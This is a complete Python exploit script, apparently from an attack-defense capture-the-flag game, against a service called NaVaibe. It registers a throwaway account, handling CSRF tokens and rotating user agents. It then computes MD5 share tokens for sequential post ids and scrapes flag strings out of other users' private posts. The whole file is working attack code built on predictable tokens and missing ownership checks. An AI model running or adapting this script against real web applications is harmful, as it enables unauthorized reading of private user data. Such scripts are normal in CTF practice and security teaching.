#!/usr/bin/env python3
"""
NaVaibe exploit: predictable post share token.

Posts get a share_token = MD5(post.id). The share page is available to any
authenticated user and does not check ownership. A scout computes the token
for every post id and reads private post bodies.

Usage:
  ./share_token.py <host> [port] [start] [end]
"""

import hashlib
import random
import re
import string
import sys
from urllib.parse import urlparse

import requests
from bs4 import BeautifulSoup

DEFAULT_PORT = 3100
START = 1
END = 300
TIMEOUT = 10
FLAG_RE = r"(?:[A-Za-z0-9_]{2,32}\{[^}\n]{1,200}\}|[A-Z0-9]{31}=)"
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
]


def normalize_host(host):
    if not host.startswith("http"):
        host = f"http://{host}"
    parsed = urlparse(host)
    if parsed.port is None:
        host = f"{parsed.scheme}://{parsed.hostname}:{DEFAULT_PORT}"
    return host.rstrip("/")


BASE = normalize_host(sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1")


def rnd_string(length=12):
    alphabet = string.ascii_lowercase + string.digits
    return "".join(random.choice(alphabet) for _ in range(length))


def new_session():
    session = requests.Session()
    session.headers.update(
        {
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        }
    )
    return session


def get_csrf(html):
    soup = BeautifulSoup(html, "html.parser")
    meta = soup.find("meta", attrs={"name": "csrf-token"})
    if meta and meta.get("content"):
        return meta["content"]
    field = soup.find("input", attrs={"name": "authenticity_token"})
    return field["value"] if field and field.get("value") else None


def register(session):
    nickname = rnd_string(12)
    password = rnd_string(14)
    page = session.get(f"{BASE}/signup", timeout=TIMEOUT)
    page.raise_for_status()
    token = get_csrf(page.text)
    if not token:
        return False
    response = session.post(
        f"{BASE}/signup",
        data={
            "authenticity_token": token,
            "user[email]": f"{nickname}@navaibe.local",
            "user[nickname]": nickname,
            "user[password]": password,
            "user[password_confirmation]": password,
            "commit": "Зарегистрироваться",
        },
        timeout=TIMEOUT,
        allow_redirects=True,
    )
    return 'data-user-signed-in="true"' in response.text


def main():
    session = new_session()
    if not register(session):
        print("[-] Не удалось зарегистрировать scout", file=sys.stderr, flush=True)
        sys.exit(1)

    found = set()

    for post_id in range(START, END + 1):
        token = hashlib.md5(str(post_id).encode()).hexdigest()
        response = session.get(f"{BASE}/share/{token}", timeout=TIMEOUT)
        if response.status_code != 200:
            continue

        soup = BeautifulSoup(response.text, "html.parser")
        body = soup.select_one(".post-body")
        if not body:
            continue

        for flag in re.findall(FLAG_RE, body.get_text(" ", strip=True)):
            if flag not in found:
                found.add(flag)
                print(flag, flush=True)

        if post_id % 100 == 0:
            print(f"[*] Проверено постов: {post_id}", file=sys.stderr, flush=True)

    if not found:
        print("[-] Флаги не найдены. Проверьте диапазон.", file=sys.stderr, flush=True)


if __name__ == "__main__":
    main()
